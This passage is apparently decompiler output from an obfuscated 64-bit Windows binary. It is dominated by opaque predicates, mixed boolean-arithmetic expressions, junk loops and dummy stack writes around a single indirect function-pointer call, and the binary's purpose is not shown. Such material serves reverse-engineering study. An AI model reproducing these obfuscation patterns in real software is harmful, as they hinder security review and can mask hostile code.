          puVar31 = puVar30 + -lVar20 + lVar19 + lVar18 + lVar17;
          *(undefined8 *)(puVar30 + -lVar20 + lVar19 + lVar18 + lVar17) = uVar35;
        }
        puStack_2e8 = &LAB_140043941;
      }
      uVar14 = (uint)&local_45;
      bVar45 = local_4c * local_4c + uVar14 * uVar14 + local_4c * uVar14 * 2 ==
               (local_4c + uVar14) * (local_4c + uVar14);
      uVar23 = local_4c ^ 0xf418dbac;
      uVar43 = local_4c ^ 0xf418dbac;
      uVar14 = local_4c ^ uVar14 ^ 0x4954232f;
      if ((uVar14 + 0x83a5bffb + (uVar14 ^ uVar14 + 0x83a5bffb) * -0x7c5a4005 >> 0x16 & 1) == 0) {
        bVar45 = bVar45 && uVar23 + 0x6f698367 + (uVar23 ^ uVar23 + 0x6f698367) * 0x6f698367 ==
                           uVar43 + 0x6f698367 + (uVar43 ^ uVar43 + 0x6f698367) * 0x6f698367;
      }
      uVar14 = local_4c + 0x18d39eb9 ^ 0x8631d2b5;
      uVar23 = local_4c + 0x18d39eb9 ^ 0x8631d2b5;
      uVar43 = local_4c ^ 0x50d77b1a;
      uVar38 = local_4c ^ 0x50d77b1a;
      puVar32 = puVar31;
      if (!(bool)((bVar45 | (uVar14 * 0x12606800 | uVar14 * -0x611db3f3 >> 0x15) ==
                            (uVar23 * 0x12606800 | uVar23 * -0x611db3f3 >> 0x15) + 1) &
                 (bVar45 | uVar43 + 0x1005054d + (uVar43 ^ uVar43 + 0x1005054d) * 0x1005054d ==
                           uVar38 + 0x1005054d + (uVar38 ^ uVar38 + 0x1005054d) * 0x1005054d))) {
        *(undefined8 *)(puVar31 + -8) = 0x140043ad9;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        puVar24 = (uint *)(puVar31 + lVar17);
        *(undefined8 *)(puVar31 + lVar17 + -8) = 0x140043ae9;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        pdVar29 = (double *)(puVar31 + lVar18 + lVar17);
        *(undefined8 *)(puVar31 + lVar18 + lVar17 + -8) = 0x140043af9;
        lVar19 = FUN_1400a69b0();
        lVar19 = -lVar19;
        *puVar24 = 0x1f44d2e2;
        uVar14 = (*puVar24 ^ 0x562d38c2) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar31[lVar19 + lVar18 + lVar17] = 0x29;
        puVar31[lVar19 + lVar18 + lVar17 + 1] = 0x37;
        puVar31[lVar19 + lVar18 + lVar17 + 2] = 0x4e;
        puVar31[lVar19 + lVar18 + lVar17 + 3] = 0x6b;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar31 + lVar19 + lVar18 + lVar17 + -8) = 0x140043b53;
        lVar20 = FUN_1400a69b0();
        puVar32 = puVar31 + -lVar20 + lVar19 + lVar18 + lVar17;
        *(undefined8 *)(puVar31 + -lVar20 + lVar19 + lVar18 + lVar17) = uVar35;
      }
      local_68 = (int)&local_68 + 0xc59e0f87;
      puVar42 = (undefined8 *)(lVar16 + 0x48);
      uVar14 = local_44 ^ (uint)&local_45 ^ 0x170c106f;
      uVar23 = uVar14 + 0x1f25f2a1;
      if ((uVar23 + (uVar14 ^ uVar23) * 0x1f25f2a1 >> 0x12 & 1) != 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_f8 = 0;
        if (((local_54 ^ 0x94ccfb3b) * 0x3bd30280 ^ (local_54 ^ 0x94ccfb3b) * -0x258859fb >> 0xd) !=
            ((local_54 ^ 0x94ccfb3b) * 0x3bd30280 ^ (local_54 ^ 0x94ccfb3b) * -0x258859fb >> 0xd)) {
          puStack_2d8 = &LAB_140043cb4;
        }
      }
      uVar14 = (uint)&local_45;
      bVar45 = uVar14 * uVar14 * 4 == uVar14 * 2 * uVar14 * 2;
      uVar23 = local_4c + 0x6aa29c93 ^ 0xba13e14f;
      uVar43 = local_4c + 0x6aa29c93 ^ 0xba13e14f;
      if (((local_4c ^ uVar14 ^ 0x8bae) * 0x9abfcf1 >> 0x11 & 1) == 0) {
        bVar45 = bVar45 && (uVar23 * -0x74111800 | uVar23 * -0x2f4e8223 >> 0x15) ==
                           (uVar43 * -0x74111800 | uVar43 * -0x2f4e8223 >> 0x15);
      }
      uVar14 = local_4c ^ 0x2b1e6f7d;
      uVar23 = local_4c ^ 0x2b1e6f7d;
      puVar31 = puVar32;
      if (!(bool)((bVar45 | uVar14 + 0x31f14119 + (uVar14 ^ uVar14 + 0x31f14119) * 0x31f14119 ==
                            uVar23 + 0x31f1411a + (uVar23 ^ uVar23 + 0x31f14119) * 0x31f14119) &
                 (bVar45 | ((local_4c ^ 0xea117fbb) * -0x16332380 ^
                           (local_4c ^ 0xea117fbb) * 0x9d399b9 >> 0xd) ==
                           ((local_4c ^ 0xea117fbb) * -0x16332380 ^
                           (local_4c ^ 0xea117fbb) * 0x9d399b9 >> 0xd)))) {
        *(undefined8 *)(puVar32 + -8) = 0x140043e16;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar32 + lVar16);
        *(undefined8 *)(puVar32 + lVar16 + -8) = 0x140043e26;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
        *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x140043e36;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0xe7ceaed4;
        uVar14 = (*puVar24 ^ 0xb27c03c8) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar32[lVar18 + lVar17 + lVar16] = 0x4c;
        puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x5d;
        puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x7b;
        puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x4f;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140043e90;
        lVar19 = FUN_1400a69b0();
        puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      local_58 = (int)&local_58 + 0x94aa5d;
      pcVar41 = (code *)*puVar42;
      uStack_fc = ((local_44 ^ (uint)&local_45 ^ 0xf88a5d49) * -0xf073d80 >> 0x18 & 1) == 0;
      if (!(bool)uStack_fc) {
        uVar26 = (ulonglong)(((uint)&local_45 & 3) + 1);
        puStack_240 = &LAB_140043f16;
        uVar14 = 0;
        puVar32 = puVar31;
        do {
          uVar38 = (uint)&local_45;
          uVar36 = (ulonglong)&local_45 & 0xffffffff;
          uVar27 = (uVar36 + (ulonglong)
                             (((local_4c ^ uVar38) + 0xaa874965 ^ 0x49774965) * -0x1c0fffff >> 0x15
                             & 0x3ff) * 0x3001) * 0x1c;
          uVar36 = (uVar36 + (ulonglong)
                             (((local_4c ^ uVar38) + 0x5f78d852 ^ 0x7a1f7d3a) * -0x5a985a97 >> 0x15
                             & 0x3ff) * 0x3001) * 3;
          auVar4._8_8_ = 0;
          auVar4._0_8_ = uVar27;
          uVar25 = uVar27 + (ulonglong)(SUB164(auVar4 * ZEXT816(0xaaa71c84bd3c1),8) >> 1) * -0x3001
                   + uVar36 % 0x3001;
          auVar5._8_8_ = 0;
          auVar5._0_8_ = uVar25;
          bVar45 = (uVar27 + uVar36) % 0x3001 ==
                   uVar25 + SUB168(auVar5 * ZEXT816(0x55538e425e9e1),8) * -0x3001;
          uVar23 = local_4c ^ 0xb1c88d74;
          uVar43 = local_4c ^ 0xb1c88d74;
          if ((((local_4c ^ uVar38) + 0xce61a275 ^ 0x2fcf385a) * 0x61ae9a2f >> 0x1e & 1) == 0) {
            bVar45 = bVar45 && uVar23 + 0xc6567dd6 + (uVar23 ^ uVar23 + 0xc6567dd6) * -0x39a98229 ==
                               uVar43 + 0xc6567dd6 + (uVar43 ^ uVar43 + 0xc6567dd6) * -0x39a98229;
          }
          uVar23 = local_4c + 0xb06b3941 ^ 0xe0e6220;
          uVar43 = local_4c + 0xb06b3941 ^ 0xe0e6220;
          uVar38 = local_4c ^ 0x57ec0eba;
          uVar33 = local_4c ^ 0x57ec0eba;
          puVar31 = puVar32;
          if (!(bool)((bVar45 | (uVar23 * 0x2adb0800 | uVar23 * -0x419aa49f >> 0x15) ==
                                (uVar43 * 0x2adb0800 | uVar43 * -0x419aa49f >> 0x15) + 1) &
                     (bVar45 | uVar38 + 0xc526d93e + (uVar38 ^ uVar38 + 0xc526d93e) * -0x3ad926c1 ==
                               uVar33 + 0xc526d93e + (uVar33 ^ uVar33 + 0xc526d93e) * -0x3ad926c1)))
          {
            *(undefined8 *)(puVar32 + -8) = 0x140044140;
            lVar16 = FUN_1400a69b0();
            lVar16 = -lVar16;
            puVar24 = (uint *)(puVar32 + lVar16);
            *(undefined8 *)(puVar32 + lVar16 + -8) = 0x140044150;
            lVar17 = FUN_1400a69b0();
            lVar17 = -lVar17;
            pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
            *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x140044160;
            lVar18 = FUN_1400a69b0();
            lVar18 = -lVar18;
            *puVar24 = 0xe4fb38af;
            uVar23 = (*puVar24 ^ 0xcb77b1cc) * -0x61c8864f;
            uVar23 = uVar23 ^ uVar23 >> 7;
            *pdVar29 = (double)(int)uVar23;
            *puVar24 = (uint)(longlong)*pdVar29;
            puVar32[lVar18 + lVar17 + lVar16] = 0x1b;
            puVar32[lVar18 + lVar17 + lVar16 + 1] = 100;
            puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x72;
            puVar32[lVar18 + lVar17 + lVar16 + 3] = 10;
            uVar35 = CONCAT44(uVar23,uVar23);
            *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x1400441ba;
            lVar19 = FUN_1400a69b0();
            puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
            *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
          }
          uVar14 = uVar14 + 1;
          puVar32 = puVar31;
        } while (uVar14 < (uint)uVar26);
      }
      uVar35 = local_1f8;
      local_58 = (int)&local_58 + 0xdcf04e45;
      uVar14 = (uint)&local_45;
      iVar15 = uVar14 + local_4c;
      iVar28 = uVar14 * uVar14;
      iVar44 = local_4c * local_4c;
      bVar45 = iVar15 * iVar15 * iVar15 * iVar15 * iVar15 ==
               iVar28 * iVar28 * uVar14 + iVar28 * iVar28 * local_4c * 5 +
               iVar44 * iVar44 * local_4c + iVar28 * uVar14 * iVar44 * 10 +
               iVar28 * iVar44 * local_4c * 10 + uVar14 * iVar44 * iVar44 * 5;
      uVar23 = local_4c ^ 0x6fd17573;
      uVar43 = local_4c ^ 0x6fd17573;
      if (((local_4c ^ uVar14 ^ 0x161f18) * 0x571c0b7f >> 0x14 & 1) == 0) {
        bVar45 = bVar45 && uVar23 + 0x7713b888 + (uVar23 ^ uVar23 + 0x7713b888) * 0x7713b889 ==
                           uVar43 + 0x7713b888 + (uVar43 ^ uVar43 + 0x7713b888) * 0x7713b889;
      }
      puVar32 = puVar31;
      if (!(bool)((bVar45 | ((local_4c ^ 0x9f717e87) * 0xe42b480 ^
                            (local_4c ^ 0x9f717e87) * 0x541c8569 >> 0xd) ==
                            ((local_4c ^ 0x9f717e87) * 0xe42b480 ^
                            (local_4c ^ 0x9f717e87) * 0x541c8569 >> 0xd) + 1) &
                 (bVar45 | ((local_4c ^ 0x3a397013) * 0x63726b80 ^
                           (local_4c ^ 0x3a397013) * -0x33391b29 >> 0xd) ==
                           ((local_4c ^ 0x3a397013) * 0x63726b80 ^
                           (local_4c ^ 0x3a397013) * -0x33391b29 >> 0xd)))) {
        *(undefined8 *)(puVar31 + -8) = 0x140044437;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar31 + lVar16);
        *(undefined8 *)(puVar31 + lVar16 + -8) = 0x140044447;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
        *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x140044457;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0x849aeed2;
        uVar14 = (*puVar24 ^ 0xc23c372d) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar31[lVar18 + lVar17 + lVar16] = 0x65;
        puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x6b;
        puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x65;
        puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x6e;
        uVar39 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x1400444b1;
        lVar19 = FUN_1400a69b0();
        puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar39;
      }
      uVar14 = local_44 ^ (uint)&local_45 ^ 0x130b8034;
      uVar23 = uVar14 + 0x4cd65285;
      puVar31 = puVar32;
      if ((uVar23 + (uVar14 ^ uVar23) * 0x4cd65285 >> 8 & 1) != 0) {
        uVar38 = (uint)&local_45;
        uVar14 = local_4c ^ uVar38 ^ 0x46719365;
        uVar43 = DAT_1400c3820 + uVar14 + 0x5804d172 + (uVar14 ^ uVar14 + 0x5804d172) * 0x5804d173;
        bVar22 = (byte)DAT_1400c3820 ^ (byte)&local_45;
        bVar21 = bVar22 & 0x1f;
        bVar22 = bVar22 & 0x1f;
        bVar45 = (ulonglong)
                 (((local_4c << bVar21 | local_4c >> 0x20 - bVar21) ^ local_4c >> 0xd) * 0x72b78059)
                 % 0xffd ==
                 (ulonglong)
                 (((local_4c << bVar22 | local_4c >> 0x20 - bVar22) ^ local_4c >> 0xd) * 0x3d202541)
                 % 0xffd;
        uVar14 = local_4c + 0xa6bbc6c6 ^ 0xc366739;
        uVar23 = local_4c + 0xa6bbc6c6 ^ 0xc366739;
        if ((((local_4c ^ uVar38) + 0xdd8c100f ^ 0x18179e) * -0x5fc37800 >> 0x1d & 1) == 0) {
          bVar45 = bVar45 && (uVar14 * 0x6d0ff800 | uVar14 * -0x55725e01 >> 0x15) ==
                             (uVar23 * 0x6d0ff800 | uVar23 * -0x55725e01 >> 0x15);
        }
        uVar14 = local_4c + 0xc76d2c83 ^ 0xdc3b46a0;
        uVar23 = local_4c + 0xc76d2c83 ^ 0xdc3b46a0;
        DAT_1400c3820 = uVar43;
        if (!(bool)((bVar45 | ((local_4c ^ 0x93b614d7) * -0x33698080 ^
                              (local_4c ^ 0x93b614d7) * -0x6666d301 >> 0xd) ==
                              ((local_4c ^ 0x93b614d7) * -0x33698080 ^
                              (local_4c ^ 0x93b614d7) * -0x6666d301 >> 0xd) + 1) &
                   (bVar45 | (uVar14 * -0x4caee800 | uVar14 * 0x1b566a23 >> 0x15) ==
                             (uVar23 * -0x4caee800 | uVar23 * 0x1b566a23 >> 0x15)))) {
          *(undefined8 *)(puVar32 + -8) = 0x1400446e9;
          lVar16 = FUN_1400a69b0();
          lVar16 = -lVar16;
          puVar24 = (uint *)(puVar32 + lVar16);
          *(undefined8 *)(puVar32 + lVar16 + -8) = 0x1400446f9;
          lVar17 = FUN_1400a69b0();
          lVar17 = -lVar17;
          pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
          *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x140044709;
          lVar18 = FUN_1400a69b0();
          lVar18 = -lVar18;
          *puVar24 = 0x323e05c6;
          uVar14 = (*puVar24 ^ 0x21d4d5cd) * -0x61c8864f;
          uVar14 = uVar14 ^ uVar14 >> 7;
          *pdVar29 = (double)(int)uVar14;
          *puVar24 = (uint)(longlong)*pdVar29;
          puVar32[lVar18 + lVar17 + lVar16] = 100;
          puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x78;
          puVar32[lVar18 + lVar17 + lVar16 + 2] = 5;
          puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x4c;
          uVar39 = CONCAT44(uVar14,uVar14);
          *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140044763;
          lVar19 = FUN_1400a69b0();
          puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
          *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar39;
        }
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_108 = 0;
      }
      plVar40 = local_1d8;
      uVar14 = local_44 ^ (uint)&local_45 ^ 0x25ab60a8;
      uVar23 = uVar14 + 0xeb1f84da;
      uStack_10c = (uVar23 + (uVar14 ^ uVar23) * -0x14e07b25 >> 0xe & 1) == 0;
      if (!(bool)uStack_10c) {
        puStack_290 = &LAB_140044895;
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
      }
      local_60 = (int)&local_60 + 0x1b154d19;
      uStack_114 = (((local_44 ^ (uint)&local_45) + 0x2b966d7f ^ 0x6518bfd0) * 0x76957800 >> 0x1c &
                   1) == 0;
      puVar32 = puVar31;
      if (!(bool)uStack_114) {
        uVar38 = (uint)&local_45;
        uVar14 = local_4c ^ uVar38 ^ 0xd4feb689;
        uVar23 = DAT_1400c3820 + (uVar14 * 0x2e9c080 ^ uVar14 * 0x7005d381 >> 0xd);
        bVar21 = (byte)DAT_1400c3820 ^ (byte)&local_45;
        bVar45 = ((ulonglong)
                  ((local_4c << (bVar21 & 0x1f) | local_4c >> 0x20 - (bVar21 & 0x1f)) ^
                  (local_4c << (bVar21 & 0x1f) | local_4c >> 0x20 - (bVar21 & 0x1f))) * 0xc2835da7)
                 % 0xfff1 ==
                 ((ulonglong)(0 << (bVar21 & 0x1f) | 0U >> 0x20 - (bVar21 & 0x1f)) * 0xc2835da7) %
                 0xfff1;
        uVar14 = local_4c ^ 0xdda3aa4d;
        uVar43 = local_4c ^ 0xdda3aa4d;
        if (((local_4c ^ uVar38 ^ 0x9b50) * -0x4ba79a29 >> 0xf & 1) == 0) {
          bVar45 = bVar45 && uVar14 + 0xef9e5bff + (uVar14 ^ uVar14 + 0xef9e5bff) * -0x1061a401 ==
                             uVar43 + 0xef9e5bff + (uVar43 ^ uVar43 + 0xef9e5bff) * -0x1061a401;
        }
        uVar14 = local_4c + 0xdd0ca65e ^ 0x8c5fe28a;
        uVar43 = local_4c + 0xdd0ca65e ^ 0x8c5fe28a;
        DAT_1400c3820 = uVar23;
        if (!(bool)((bVar45 | (uVar14 * -0x65d95800 | uVar14 * 0x515344d5 >> 0x15) ==
                              (uVar43 * -0x65d95800 | uVar43 * 0x515344d5 >> 0x15) + 1) &
                   (bVar45 | ((local_4c ^ 0xa1aaf8a) * 0x78c3d880 ^
                             (local_4c ^ 0xa1aaf8a) * 0xef187b1 >> 0xd) ==
                             ((local_4c ^ 0xa1aaf8a) * 0x78c3d880 ^
                             (local_4c ^ 0xa1aaf8a) * 0xef187b1 >> 0xd)))) {
          *(undefined8 *)(puVar31 + -8) = 0x140044b67;
          lVar16 = FUN_1400a69b0();
          lVar16 = -lVar16;
          puVar24 = (uint *)(puVar31 + lVar16);
          *(undefined8 *)(puVar31 + lVar16 + -8) = 0x140044b77;
          lVar17 = FUN_1400a69b0();
          lVar17 = -lVar17;
          pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
          *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x140044b87;
          lVar18 = FUN_1400a69b0();
          lVar18 = -lVar18;
          *puVar24 = 0x8ffedd9;
          uVar14 = (*puVar24 ^ 0xdee0080c) * -0x61c8864f;
          uVar14 = uVar14 ^ uVar14 >> 7;
          *pdVar29 = (double)(int)uVar14;
          *puVar24 = (uint)(longlong)*pdVar29;
          puVar31[lVar18 + lVar17 + lVar16] = 0x3a;
          puVar31[lVar18 + lVar17 + lVar16 + 1] = 6;
          puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x36;
          puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x6c;
          uVar39 = CONCAT44(uVar14,uVar14);
          *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x140044be1;
          lVar19 = FUN_1400a69b0();
          puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
          *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar39;
        }
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uVar23 = (local_54 ^ 0xc90ac1e7) + 0x4902237d;
        uVar14 = (local_54 ^ 0xc90ac1e7) + 0x4902237d;
        uStack_118 = 0;
        if (uVar23 + (local_54 ^ 0xc90ac1e7 ^ uVar23) * 0x4902237d !=
            uVar14 + (local_54 ^ 0xc90ac1e7 ^ uVar14) * 0x4902237d) {
          puStack_260 = &LAB_140044c9a;
        }
      }
      uVar14 = local_44 ^ (uint)&local_45 ^ 0xc3123534;
      uStack_11c = ((uVar14 * -0x204c1580 ^ uVar14 * 0x5dbf67d5 >> 0xd) >> 0xb & 1) == 0;
      if (!(bool)uStack_11c) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        puStack_2a0 = &LAB_140044d70;
        uStack_120 = 0;
      }
      local_6c = (int)&local_6c + 0x79304e3d;
      *(undefined4 *)(puVar32 + -0x10) = 0;
      *(undefined4 *)(puVar32 + -8) = 5;
      *(undefined8 *)(puVar32 + -0x38) = 0x140044da6;
      local_1cc = (*pcVar41)(plVar40,uVar35,0,0);
      uStack_124 = (((local_44 ^ (uint)&local_45) + 0x1dd96fd1 ^ 0x5fa6ed0) * 0x18080800 >> 0x1b & 1
                   ) == 0;
      if (!(bool)uStack_124) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_128 = 0;
      }
      local_5c = (int)&local_5c + 0x81e09867;
      puStack_298 = &LAB_140044ec3;
      local_58 = (int)&local_58 + 0xdf847dd7;
      uStack_12c = ((local_44 ^ (uint)&local_45 ^ 0x4c5e6952) * 0x3c6da780 >> 0x1d & 1) == 0;
      if (!(bool)uStack_12c) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        puStack_2b8 = &LAB_140044fcc;
      }
      local_64 = (int)&local_64 + 0x3e7f63db;
      puVar31 = puVar32;
      if (-1 < local_1cc) {
        uVar23 = local_4c * 0x9e37 + 0x70a7;
        uVar14 = local_4c * 0x9e37 + 0x1d43;
        bVar45 = ((uVar23 ^ (uVar23 & 0xffff) >> 7) * 0xf301 + 0x29a & 0xffff) ==
                 ((uVar14 ^ (uVar14 & 0xffff) >> 7) * 0xf301 + 0x8c8e & 0xffff);
        uVar14 = (local_4c ^ (uint)&local_45 ^ 0x1d37efda) * 0x6432e8cd;
        if (((uVar14 >> 0x1f ^ uVar14 >> 0xb) & 1) == 0) {
          bVar45 = bVar45 && ((local_4c ^ 0xb667bb3e) * -0x39e11980 ^
                             (local_4c ^ 0xb667bb3e) * -0x473c233 >> 0xd) ==
                             ((local_4c ^ 0xb667bb3e) * -0x39e11980 ^
                             (local_4c ^ 0xb667bb3e) * -0x473c233 >> 0xd);
        }
        uVar14 = local_4c + 0xa69c16e ^ 0x56711d0d;
        uVar23 = local_4c + 0xa69c16e ^ 0x56711d0d;
        if (!(bool)((bVar45 | (uVar14 * -0x391ce800 | uVar14 * 0x5c18dc63 >> 0x15) ==
                              (uVar23 * -0x391ce800 | uVar23 * 0x5c18dc63 >> 0x15) + 1) &
                   (bVar45 | ((local_4c ^ 0x86112926) * -0x4778a080 ^
                             (local_4c ^ 0x86112926) * 0x71710ebf >> 0xd) ==
                             ((local_4c ^ 0x86112926) * -0x4778a080 ^
                             (local_4c ^ 0x86112926) * 0x71710ebf >> 0xd)))) {
          *(undefined8 *)(puVar32 + -8) = 0x140045163;
          lVar16 = FUN_1400a69b0();
          lVar16 = -lVar16;
          puVar24 = (uint *)(puVar32 + lVar16);
          *(undefined8 *)(puVar32 + lVar16 + -8) = 0x140045173;
          lVar17 = FUN_1400a69b0();
          lVar17 = -lVar17;
          pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
          *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x140045183;
          lVar18 = FUN_1400a69b0();
          lVar18 = -lVar18;
          *puVar24 = 0xde8d82e6;
          uVar14 = (*puVar24 ^ 0xa9009d02) * -0x61c8864f;
          uVar14 = uVar14 ^ uVar14 >> 7;
          *pdVar29 = (double)(int)uVar14;
          *puVar24 = (uint)(longlong)*pdVar29;
          puVar32[lVar18 + lVar17 + lVar16] = 0x2f;
          puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x43;
          puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x35;
          puVar32[lVar18 + lVar17 + lVar16 + 3] = 0xe;
          uVar35 = CONCAT44(uVar14,uVar14);
          *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x1400451dd;
          lVar19 = FUN_1400a69b0();
          puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
          *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
        }
        uVar14 = local_44 ^ (uint)&local_45 ^ 0x7f1e8459;
        uVar23 = uVar14 + 0xc01c64be;
        if ((uVar23 + (uVar14 ^ uVar23) * -0x3fe39b41 >> 9 & 1) != 0) {
          uVar14 = 0;
          do {
            uVar14 = uVar14 + 1;
          } while (uVar14 < ((uint)&local_45 & 3) + 1);
          puStack_300 = &LAB_1400452ee;
          uStack_138 = 0;
        }
        local_5c = (int)&local_5c + 0x10ded4ed;
        local_1dc = 0;
      }
      uVar14 = local_44 ^ (uint)&local_45 ^ 0xb09e1266;
      uVar23 = uVar14 + 0xe712af26;
      uStack_13c = (uVar23 + (uVar14 ^ uVar23) * -0x18ed50d9 >> 3 & 1) == 0;
      puVar32 = puVar31;
      if (!(bool)uStack_13c) {
        uVar23 = local_4c * 0x9e37 + 0x2940;
        uVar14 = local_4c * 0x9e37 + 0x288a;
        bVar45 = ((uVar23 ^ (uVar23 & 0xffff) >> 7) * 0xf301 + 0x5eb9 & 0xffff) ==
                 ((uVar14 ^ (uVar14 & 0xffff) >> 7) * 0xf301 + 0x341 & 0xffff);
        uVar14 = local_4c + 0xef6abbc7 ^ 0x38c6bce6;
        uVar23 = local_4c + 0xef6abbc7 ^ 0x38c6bce6;
        if (((local_4c ^ (uint)&local_45 ^ 0xb189) * 0x78eb8fe5 >> 0xf & 1) == 0) {
          bVar45 = bVar45 && (uVar14 * 0x60390800 | uVar14 * -0x2853f8df >> 0x15) ==
                             (uVar23 * 0x60390800 | uVar23 * -0x2853f8df >> 0x15);
        }
        uVar14 = local_4c ^ 0x347430fe;
        uVar23 = local_4c ^ 0x347430fe;
        if (!(bool)((bVar45 | ((local_4c ^ 0x72be1b8d) * -0x5a1d6e80 ^
                              (local_4c ^ 0x72be1b8d) * -0xab43add >> 0xd) ==
                              ((local_4c ^ 0x72be1b8d) * -0x5a1d6e80 ^
                              (local_4c ^ 0x72be1b8d) * -0xab43add >> 0xd) + 1) &
                   (bVar45 | uVar14 + 0x7462bd0e + (uVar14 ^ uVar14 + 0x7462bd0e) * 0x7462bd0f ==
                             uVar23 + 0x7462bd0e + (uVar23 ^ uVar23 + 0x7462bd0e) * 0x7462bd0f))) {
          *(undefined8 *)(puVar31 + -8) = 0x1400454fa;
          lVar16 = FUN_1400a69b0();
          lVar16 = -lVar16;
          puVar24 = (uint *)(puVar31 + lVar16);
          *(undefined8 *)(puVar31 + lVar16 + -8) = 0x14004550a;
          lVar17 = FUN_1400a69b0();
          lVar17 = -lVar17;
          pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
          *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x14004551a;
          lVar18 = FUN_1400a69b0();
          lVar18 = -lVar18;
          *puVar24 = 0x4cbb7f32;
          uVar14 = (*puVar24 ^ 0x78ae4abb) * -0x61c8864f;
          uVar14 = uVar14 ^ uVar14 >> 7;
          *pdVar29 = (double)(int)uVar14;
          *puVar24 = (uint)(longlong)*pdVar29;
          puVar31[lVar18 + lVar17 + lVar16] = 0x50;
          puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x5b;
          puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x4b;
          puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x1b;
          uVar35 = CONCAT44(uVar14,uVar14);
          *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x140045574;
          lVar19 = FUN_1400a69b0();
          puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
          *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
        }
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_140 = 0;
      }
